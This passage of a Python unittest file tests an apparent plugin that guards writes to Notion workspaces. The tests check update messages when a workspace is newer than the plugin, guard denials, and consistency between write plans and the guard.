        self.assertIn("has the Access", self.tool(COMPANY, "notion-fetch", {"id": project}, json.dumps({"text": text})))
        self.hook("prompt.py", {"hook_event_name": "UserPromptSubmit", "prompt": "something else"})
        self.assertEqual(self.tool(COMPANY, "notion-fetch", {"id": project}, json.dumps({"text": text})), "")

    def test_the_prompt_hook_finds_the_run_where_session_puts_it(self):
        sys.path.insert(0, str(HOOKS))
        try:
            import prompt as routine  # noqa: E402
        finally:
            sys.path.remove(str(HOOKS))
        env = self.env()
        self.assertEqual(Path(routine.run_file(self.session_id, env)), runs.run_dir(self.session_id, env) / "run.json")
        bare = {k: v for k, v in env.items() if k != "ABRAIN_STATE_DIR"}
        self.assertEqual(Path(routine.run_file("a/b c", bare)), session.session_dir("a/b c", bare) / "run" / "run.json")



class TestAWorkspaceNewerThanThePlugin(CommandCase):
    """A workspace its admin brought to a later abrain, met by a Mac whose plugin was not updated yet: each place that meets it says what to do, in
    the same words, and none sends the person to a command that changes nothing, or that would bring the workspace back."""

    NEXT = "9.0.0"
    FIX = "update the plugin on this Mac (/plugin, the Installed tab, Update now), then type /abrain:connect"

    def setUp(self):
        super().setUp()
        self.was = "was built by a newer abrain than this Mac's (company pack %s, this Mac has %s)" % (self.NEXT, PACKS["company"]["version"])
        self.later = dict(self.company, pack_version=self.NEXT, modules=self.company["modules"] + ["lending"])  # a module this plugin has never heard of

    def started(self, binding):
        self.write_binding(binding)
        return self.hook("start.py", {"hook_event_name": "SessionStart", "source": "startup"})

    def test_a_column_this_mac_does_not_know(self):
        """Its modules known, the workspace is written to: a column a later version added read as a misspelt one, with no word of the update."""
        sent = {"parent": {"data_source_id": self.company["databases"]["Tasks"]["data_source_id"]}, "pages": [{"properties": {"Name": "x", "Lent to": "y"}}]}
        for version, told in ((self.NEXT, True), (PACKS["company"]["version"], False)):
            verdict = checks.check_tool_call("mcp__%s__notion-create-pages" % COMPANY, sent, {COMPANY: dict(self.company, pack_version=version)}, PACKS, {"markers": [checks.WRITE_MARKER]})
            self.assertIn("Tasks declares no property 'Lent to'", verdict.reason)
            (self.assertIn if told else self.assertNotIn)("It may be a column this Mac does not know yet: the workspace of %s was built by a newer abrain" % COMPANY, verdict.reason)
            (self.assertIn if told else self.assertNotIn)(self.FIX, verdict.reason)

    def test_the_digest_goes_on_with_the_others(self):
        self.write_binding(self.later)
        self.write_binding(personal_binding(perimeter=PERIMETER))
        note = self.typed("digest", "")
        self.assertIn("%s: left out: " % COMPANY, note)
        self.assertIn(self.FIX, note)
        inbox_of = personal_binding()["databases"]["Inbox"]["data_source_id"][:8]
        self.assertIn(PERSONAL, note.split("left out", 1)[1])
        self.assertIn(inbox_of, note)

    def test_the_module_import_waits_for_the_build(self):
        """Its columns were part of every workspace before it existed, so an « off » there was undone at the next read, once said to be done."""
        self.write_binding(dict(self.company, pack_version="3.0.13"))
        note = self.typed("module", "import off")
        self.assertIn("built with the pack 3.0.13, before the module import existed", note)
        self.assertIn("its admin types /abrain:build-workspace, everyone /abrain:connect, then this line again. Nothing was written.", note)
        self.write_binding(dict(self.company, pack_version=PACKS["company"]["version"], modules=["crm", "import"]))
        self.assertIn("module import off".replace("module ", ""), self.typed("module", "import off"))
        self.assertNotIn("before the module import existed", self.typed("module", "import off"))

    def guarded(self, binding):
        self.write_binding(binding)
        session.set_marker(self.session_id, checks.WRITE_MARKER, "test", self.env())
        payload = {"hook_event_name": "PreToolUse", "tool_name": "mcp__%s__notion-create-pages" % COMPANY, "session_id": self.session_id, "cwd": str(self.project),
                   "tool_input": {"parent": {"data_source_id": self.company["databases"]["Tasks"]["data_source_id"]}, "pages": [{"properties": {"Name": "x"}}]}}
        proc = hookrun.run(HOOKS / "guard.py", json.dumps(payload), self.env())
        self.assertEqual(proc.returncode, 0, proc.stderr)
        return json.loads(proc.stdout)["hookSpecificOutput"]

    def said(self, text, times=1):
        self.assertEqual((text.count(self.was), text.count(self.FIX)), (times, times), text)
        self.assertNotIn("does not declare", text)

    def test_the_start_text_says_it_for_that_workspace_alone(self):
        self.write_binding(current_names_only(personal_binding()))
        text = self.started(self.later)
        self.said(text)
        line = next(l for l in text.splitlines() if self.was in l)
        self.assertIn(COMPANY, line)
        self.assertIn("every write there is refused until then", line)
        self.assertIn("The person is told once", line)
        resolves = self.started(dict(self.company, pack_version=self.NEXT))  # nothing in it this plugin does not know: the guard still judges it
        self.said(resolves)
        self.assertNotIn("is refused until then", resolves)
        for version in (PACKS["company"]["version"], "3.0.12", None, "not a version"):
            with self.subTest(version):
                self.assertNotIn("newer abrain", self.started(dict(self.company, pack_version=version)))

    def test_the_guard_refuses_with_what_to_do(self):
        answer = self.guarded(self.later)
        self.assertEqual(answer["permissionDecision"], "deny")
        self.said(answer["permissionDecisionReason"])
        self.assertIn("Who acts: the person", answer["permissionDecisionReason"])
        self.assertNotIn("run /abrain:connect", answer["permissionDecisionReason"])  # the very command that brought it here
        odd = self.guarded(dict(self.later, pack_version=PACKS["company"]["version"]))["permissionDecisionReason"]
        self.assertIn("does not declare the module(s) ['lending']", odd)  # not newer: another fault, said as it is

    def test_no_hook_of_a_session_speaks_of_modules_there(self):
        """An edit is what most of a recording sends, and other hooks read the pack too: the guard gives the same sentence, the others say nothing."""
        page = new_id("9b9c")
        self.guarded(self.later)
        for tool, tool_input in (("notion-update-page", {"page_id": page, "command": "update_properties", "properties": {"Status": "Active"}}),
                                 ("notion-update-page", {"page_id": page, "command": "update_content", "content_updates": [{"old_str": "a", "new_str": "b"}]}),
                                 ("notion-create-suggested-edit", {"page_id": page, "old_text": "a", "new_text": "b"}),
                                 ("notion-move-pages", {"page_or_database_ids": [page], "new_parent": {"page_id": page}})):
            with self.subTest(tool=tool, command=tool_input.get("command")):
                payload = {"hook_event_name": "PreToolUse", "tool_name": "mcp__%s__%s" % (COMPANY, tool), "session_id": self.session_id, "cwd": str(self.project), "tool_input": tool_input}
                proc = hookrun.run(HOOKS / "guard.py", json.dumps(payload), self.env())
                self.said(json.loads(proc.stdout)["hookSpecificOutput"]["permissionDecisionReason"])
        source = self.company["databases"]["Projects"]["data_source_id"]
        text = json.dumps({"results": [{"url": "https://app.notion.com/p/%s" % page.replace("-", ""), "Name": "Shop"}], "has_more": False})
        for script, payload in (("observe.py", {"hook_event_name": "PostToolUse", "tool_name": "mcp__%s__notion-query-data-sources" % COMPANY,
                                                "tool_input": {"data": {"mode": "rows", "data_source_url": "collection://%s" % source}}, "tool_response": as_mcp(text)}),
                                ("observe.py", {"hook_event_name": "PostToolUse", "tool_name": "mcp__%s__notion-update-page" % COMPANY,
                                                "tool_input": {"page_id": page, "command": "update_properties", "properties": {"Status": "Superseded"}},
                                                "tool_response": as_mcp(json.dumps({"page_id": page}))}),
                                ("observe.py", {"hook_event_name": "PostToolUse", "tool_name": "Skill", "tool_input": {"skill": "abrain:ingest"}}),
                                ("prompt.py", {"hook_event_name": "UserPromptSubmit", "prompt": "Where does the shop stand?"}),
                                ("reply.py", {"hook_event_name": "Stop", "last_assistant_message": "The shop is open."})):
            with self.subTest(script=script, tool=payload.get("tool_name")):
                proc = hookrun.run(HOOKS / script, json.dumps(dict(payload, session_id=self.session_id, cwd=str(self.project))), self.env())
                self.assertEqual(proc.returncode, 0, proc.stderr)
                self.assertNotIn("does not declare", proc.stdout + proc.stderr)

    def test_connect_says_it_once_and_what_comes_first(self):
        for modules, version in ((self.later["modules"], self.NEXT), (self.company["modules"], self.NEXT)):
            with self.subTest(modules):
                self.session_id = "newer-" + os.urandom(4).hex()
                settings = dict(settings_for(self.company), pack_version=version, modules=modules)
                page, registry = new_id("5e5e"), self.company["databases"]["Agents registry"]["data_source_id"]
                self.typed("connect", "--connection %s" % COMPANY)
                self.tool(COMPANY, "notion-get-self", {}, json.dumps({"workspace": {"id": WORKSPACE_ID, "name": "Example"}, "user": {"id": OWNER, "name": "Owner", "type": "person"}}))
                read = self.hook("command.py", {"hook_event_name": "PostToolUse", "tool_name": "mcp__%s__notion-fetch" % COMPANY,
                                                "tool_input": {"id": page}, "tool_response": settings_page(settings, page)})
                self.said(read)
                self.assertNotIn("The settings page is incomplete", read)
                bound = self.tool(COMPANY, "notion-query-data-sources", {"data": {"mode": "rows", "data_source_url": "collection://%s" % registry}},
                                  json.dumps({"results": [], "has_more": False}))
                self.assertIn("written to", bound)
                self.said(bound)

    def test_the_doctor_says_it_and_never_sends_to_the_build(self):
        self.write_binding(self.later)
        self.said(self.typed("doctor"))
        out = self.tool(COMPANY, "notion-get-self", {}, json.dumps({"workspace": {"id": WORKSPACE_ID, "name": "Example"}, "user": {"id": OWNER, "name": "Owner", "type": "person"}}))
        self.said(out)
        self.write_binding(self.company)  # this Mac was bound before the admin's upgrade: the settings page alone says it
        self.typed("doctor")
        page = self.company["pages"]["settings"]["page_id"]
        out = self.hook("command.py", {"hook_event_name": "PostToolUse", "tool_name": "mcp__%s__notion-fetch" % COMPANY, "tool_input": {"id": page},
                                       "tool_response": settings_page(dict(settings_for(self.company), pack_version=self.NEXT), page)})
        self.said(out)
        for wrong in ("typed again brings the workspace to it", "the binding is stale, /abrain:connect rebuilds it"):
            self.assertNotIn(wrong, out)

    def test_the_two_commands_report_it_first(self):
        for name, words in (("connect", "A workspace a note says was built by a newer abrain comes first"), ("doctor", "- **A workspace newer than this Mac's plugin**")):
            end = (ROOT / "skills" / name / "SKILL.md").read_text(encoding="utf-8").split("## End", 1)[1]
            self.assertIn(words, end[:400], name)

    def test_any_other_command_ends_on_the_same_words(self):
        self.write_binding(self.later)
        self.git_repo("git@github.com:example-org/some-repo.git")
        out = self.typed("setup", "--connection %s" % COMPANY)
        self.said(out)
        self.assertIn("Nothing was written", out)

    def test_an_older_plugin_does_not_bring_the_workspace_back(self):
        """A build or a module typed on such a Mac would write its own, earlier pack on the settings page: it stops before any write."""
        self.write_binding(self.company)
        for command in ("build-workspace --pack company --connection %s --perimeter \"%s\"" % (COMPANY, PERIMETER), "module crm on --connection %s" % COMPANY):
            for modules in (self.company["modules"], self.later["modules"]):
                with self.subTest(command=command[:6], modules=len(modules)):
                    self.session_id = "newer-" + os.urandom(4).hex()
                    self.typed(*command.split(" ", 1))
                    page = self.company["pages"]["settings"]["page_id"]
                    out = self.hook("command.py", {"hook_event_name": "PostToolUse", "tool_name": "mcp__%s__notion-fetch" % COMPANY, "tool_input": {"id": page},
                                                   "tool_response": settings_page(dict(settings_for(self.company), pack_version=self.NEXT, modules=modules), page)})
                    self.said(out)
                    self.assertNotIn("Next:", out)
                    self.assertIn("Nothing was written", out)


class TestGuardAgreesWithThePlans(unittest.TestCase):
    """Every write a plan hands the model passes the guard, on a bound connection, with ids that
    are not the fixtures' counters (random ids, which the secret detectors must not take for keys)."""

    def setUp(self):
        import uuid
        self.uuid = lambda: str(uuid.uuid4())
        self.company = current_names_only(company_binding(perimeter=PERIMETER))
        self.company["databases"] = {n: {"database_id": self.uuid(), "data_source_id": self.uuid()} for n in self.company["databases"]}
        self.all = bindings(self.company)

    def call(self, tool, tool_input, context=None):
        return checks.check_tool_call("mcp__%s__%s" % (COMPANY, tool), tool_input, self.all, PACKS, context or {})

    def test_settings_page_create_and_rewrite(self):
        settings = settings_for(self.company)
        content = workspace.settings_markdown(settings)
        self.assertEqual(checks.find_secret_shapes(content), [])
        parent = self.uuid()
        verdict = self.call("notion-create-pages", {"parent": {"page_id": parent}, "pages": [{"properties": {"title": "abrain settings"}, "content": content}]},
                            {"markers": ["schema"]})
        self.assertEqual(verdict.outcome, "allow", verdict.reason)
        page = self.company["pages"]["settings"]["page_id"]
        verdict = self.call("notion-update-page", {"page_id": page, "command": "replace_content", "new_str": content},
                            {"markers": ["schema"], "pages": {checks.normalize_id(page): {"pack_row": False, "properties": {}}}})
        self.assertEqual(verdict.outcome, "allow", verdict.reason)

    def test_catch_all_rows_and_pages(self):
        resolved = workspace.resolved_pack("company", self.company["modules"], PACKS)
        props = {"Name": "General", "Kind": "Standing", "Status": "Active", "date:Last reviewed:start": workspace.today(),
                 "Access": [checks.group_value(COMPANY_GROUP)], "Written by": "Agent"}
        ds = self.company["databases"]["Projects"]["data_source_id"]
        verdict = self.call("notion-create-pages", {"parent": {"data_source_id": ds}, "pages": [{"properties": props}]})
        self.assertEqual(verdict.outcome, "allow", verdict.reason)
        personal = personal_binding()
        pds = personal["databases"]["Dossiers"]["data_source_id"]
        verdict = checks.check_tool_call("mcp__%s__notion-create-pages" % PERSONAL, {"parent": {"data_source_id": pds}, "pages": [{"properties": {
            "Name": "Administrative", "Kind": "Standing", "Status": "Active", "date:Last reviewed:start": workspace.today(), "Written by": "Agent"}}]},
            bindings(self.company, personal), PACKS, {})
        self.assertEqual(verdict.outcome, "allow", verdict.reason)
        for title, content in ((workspace.README_TITLE, "Generated from GitHub; edit it there."), ("Example", "")):
            verdict = self.call("notion-create-pages", {"parent": {"page_id": self.uuid()}, "pages": [{"properties": {"title": title}, "content": content}]})
            self.assertEqual(verdict.outcome, "allow", verdict.reason)
        self.assertIn("Projects", resolved["databases"])

    def test_wiki_on_adds_the_rule_relation(self):
        resolved = workspace.resolved_pack("company", self.company["modules"], PACKS)
        brand_kit = resolved["databases"]["Brand Kit"]
        pages = {"wiki": {"page_id": self.uuid(), "data_source_id": self.uuid()}}
        schema = live_schema(brand_kit, self.company["databases"], {})
        schema.pop("Rule")
        found = {f["property"]: f for f in workspace.diff_database(brand_kit, {"properties": schema}, self.company["databases"], pages)}
        self.assertEqual(found["Rule"]["statement"], "ADD COLUMN \"Rule\" RELATION('%s')" % workspace.dashed(pages["wiki"]["data_source_id"]))
        self.assertIsNone(workspace.diff_database(brand_kit, {"properties": schema}, self.company["databases"], {})[0]["statement"])
